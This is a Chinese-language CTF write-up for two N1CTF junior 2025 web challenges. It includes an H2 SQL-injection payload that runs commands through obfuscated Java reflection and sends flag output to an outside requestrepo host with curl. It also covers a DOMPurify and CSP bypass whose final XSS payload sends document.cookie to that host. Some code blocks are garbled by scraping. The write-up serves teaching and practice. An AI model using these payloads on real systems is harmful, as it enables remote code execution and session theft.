<!-- 来源：https://infernity.top/2025/02/12/N1CTF2025/ ｜ 抓取：2026-10-13 17:48 ｜ 发布：2025-02-12 -->
# N1CTF junior 2025 Web wp

> 赛事：2025N1CTF-junior ｜ 方向：web ｜ 原文：https://infernity.top/2025/02/12/N1CTF2025/
> 发布日期：2025-02-12 ｜ 抓取日期：2026-10-13
> 用途：本机离线查阅（`kb search --kind ctfwp`）。**版权归原作者**，不外发、不再分发。

# N1CTF junior 2025 Web wp

当时比赛没有打，一直在忙VNCTF赛后的事，忙完后才有断断续续的时间来做做。感谢baozongwi师傅提供的环境🙏。

# Gavatar

通读源码，upload.php可以写入任意文件。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 |

```
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
21
22
23
24
```

| <?php                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                             ?> rt = Class.forName( "java.lang." +r); //拼接获取Runtime类 Object gr = rt.getMethod( "get" +r).invoke( null ); //获取getRuntime对象 Method ex = rt.getMethod( "ex" + "ec" ,String.class); //获取exec方法 ex.invoke(gr, "calc" ); //调用 } } |

```
import
 java.lang.reflect.Method;
public
 
class
 
test
 {
 
public
 
static
 
void
 
main
(String[] args)
 
throws
 Exception {
 
String
 
r
 
=
 
"Run"
+
"time"
;
 Class<?> rt = Class.forName(
"java.lang."
+r); 
//拼接获取Runtime类
 
Object
 
gr
 
=
 rt.getMethod(
"get"
+r).invoke(
null
); 
//获取getRuntime对象
 
Method
 
ex
 
=
 rt.getMethod(
"ex"
+
"ec"
,String.class); 
//获取exec方法
 ex.invoke(gr,
"calc"
); 
//调用
 }
}
```

payload

| 1 2 3 4 |

```
1
2
3
4
```

| password=123456&username=admin';CREATE ALIAS Infernity AS $$ void e (String cmd) throws java.io.IOException {String r = "Run" + "time" ; Class <?> rt = Class .forName( "java.lang." +r);Object gr = rt.getMethod( "get" +r).invoke(null);Method ex = rt.getMethod( "ex" + "ec" ,String. class ); ex .invoke( gr ,cmd);}$$ CALL Infernity('curl http: //rp1hua27.requestrepo.com?`/readflag`');-- |

```
password=123456&username=admin';CREATE ALIAS Infernity 
AS
 
$$ void 
e
(String cmd) throws java.io.IOException 
{String r = 
"Run"
+
"time"
;
Class
<?> rt = 
Class
.forName(
"java.lang."
+r);Object 
gr
 = rt.getMethod(
"get"
+r).invoke(null);Method 
ex
 = rt.getMethod(
"ex"
+
"ec"
,String.
class
);
ex
.invoke(
gr
,cmd);}$$
CALL Infernity('curl http:
//rp1hua27.requestrepo.com?`/readflag`');--
```

# display

看index.js，这里给了一个预览页面，可以把base64加密后的payload get传参进来看看效果。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 |

```
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
21
22
23
24
25
26
27
28
29
30
31
32
33
34
```

| function getQueryParam ( param ) { const urlParams = new URLSearchParams ( window . location . search ); return urlParams. get (param); } // Sanitize content using DOMPurify function sanitizeContent ( text ) { // Only allow <h1>, <h2>, tags and plain text const config = { ALLOWED_TAGS : [ 'h1' , 'h2' ] }; return DOMPurify . sanitize (text, config); } document . addEventListener ( "DOMContentLoaded" , function ( ) { const textInput = document . getElementById ( 'text-input' ); const insertButton = document . getElementById ( 'insert-btn' ); const contentDisplay = document . getElementById ( 'content-display' ); const queryText = getQueryParam ( 'text' ); if (queryText) { const sanitizedText = sanitizeContent ( atob ( decodeURI (queryText))); if (sanitizedText. length > 0 ) { textInput. innerHTML = sanitizedText; // 写入预览区 contentDisplay. innerHTML = textInput. innerText ; // 写入效果显示区 insertButton. disabled = false ; } else { textInput. innerText = "Only allow h1, h2 tags and plain text" ; } } }); |

```
function
 
getQueryParam
(
param
) {
 
const
 urlParams = 
new
 
URLSearchParams
(
window
.
location
.
search
);
 
return
 urlParams.
get
(param);
}
// Sanitize content using DOMPurify
function
 
sanitizeContent
(
text
) {
 
// Only allow <h1>, <h2>, tags and plain text
 
const
 config = {
 
ALLOWED_TAGS
: [
'h1'
, 
'h2'
]
 };
 
return
 
DOMPurify
.
sanitize
(text, config);
}
document
.
addEventListener
(
"DOMContentLoaded"
, 
function
(
) {
 
const
 textInput = 
document
.
getElementById
(
'text-input'
);
 
const
 insertButton = 
document
.
getElementById
(
'insert-btn'
);
 
const
 contentDisplay = 
document
.
getElementById
(
'content-display'
);
 
const
 queryText = 
getQueryParam
(
'text'
);
 
if
 (queryText) {
 
const
 sanitizedText = 
sanitizeContent
(
atob
(
decodeURI
(queryText)));
 
if
 (sanitizedText.
length
 > 
0
) {
 textInput.
innerHTML
 = sanitizedText; 
// 写入预览区
 contentDisplay.
innerHTML
 = textInput.
innerText
; 
// 写入效果显示区
 insertButton.
disabled
 = 
false
; 
 } 
else
 {
 textInput.
innerText
 = 
"Only allow h1, h2 tags and plain text"
;
 }
 }
});
```

注意这里，利用了两次 innerHTML

| 1 2 |

```
1
2
```

| textInput.innerHTML = sanitizedText ; // 写入预览区 contentDisplay.innerHTML = textInput.innerText ; // 写入效果显示区 |

```
textInput.innerHTML
 = sanitizedText
; // 写入预览区
contentDisplay.innerHTML
 = textInput.innerText
; // 写入效果显示区
```

可以利用 HTML 实体编码绕过，又根据 hint： 用iframe嵌入子页面可以重新唤起DOM解析器解析script标签

| 1 |

```
1
```

| < iframe srcdoc = "<script>alert(1)</script>" > </ iframe > |

```
<
iframe
 
srcdoc
=
"<script>alert(1)</script>"
>
</
iframe
>
```

<iframe> 标签：这表示一个内嵌框架，它允许在当前页面中嵌入另一个 HTML 文档。 srcdoc 属性允许直接将 HTML 内容作为字符串传递，而无需通过 URL 加载。

<iframe> 标签：这表示一个内嵌框架，它允许在当前页面中嵌入另一个 HTML 文档。 srcdoc 属性允许直接将 HTML 内容作为字符串传递，而无需通过 URL 加载。

还要注意app.js里的csp：

| 1 |

```
1
```

| const csp = "script-src 'self'; object-src 'none'; base-uri 'none';" ; |

```
const
 csp = 
"script-src 'self'; object-src 'none'; base-uri 'none';"
;
```

script-src 'self'; 这一部分规定了脚本资源只能从当前页面的源（即同一域名）加载，禁止从其他域名加载脚本，防止恶意脚本注入。

object-src 'none'; 这一部分禁止加载任何对象资源（如 <object> , <embed> , <applet> 等标签的内容），增强页面安全性，防止恶意的插件或嵌入内容。

base-uri 'none'; 这一部分禁止页面设置 <base> 标签的 href 属性，避免通过修改页面基准URL来进行潜在的攻击。

这里用 404 页面绕过， script 标签引入 404 页面执行 JS

| 1 2 3 |

```
1
2
3
```

| app. use ( ( req, res ) => { res. status ( 200 ). type ( 'text/plain' ). send ( ` ${ decodeURI (req.path)} : invalid path` ); }); // 404 页面 |

```
app.
use
(
(
req, res
) =>
 {
 res.
status
(
200
).
type
(
'text/plain'
).
send
(
`
${
decodeURI
(req.path)}
 : invalid path`
);
}); 
// 404 页面
```

总payload：

| 1 |

```
1
```

| &lt; iframe srcdoc=" &lt; script src=.//%0Afetch('http://rp1hua27.requestrepo.com'+document.cookie);// &gt; &lt; /script &gt; " &gt; &lt; /iframe &gt; |

```
&lt;
iframe srcdoc="
&lt;
script src=.//%0Afetch('http://rp1hua27.requestrepo.com'+document.cookie);//
&gt;
&lt;
/script
&gt;
"
&gt;
&lt;
/iframe
&gt;
```

base64加密后输入即可。
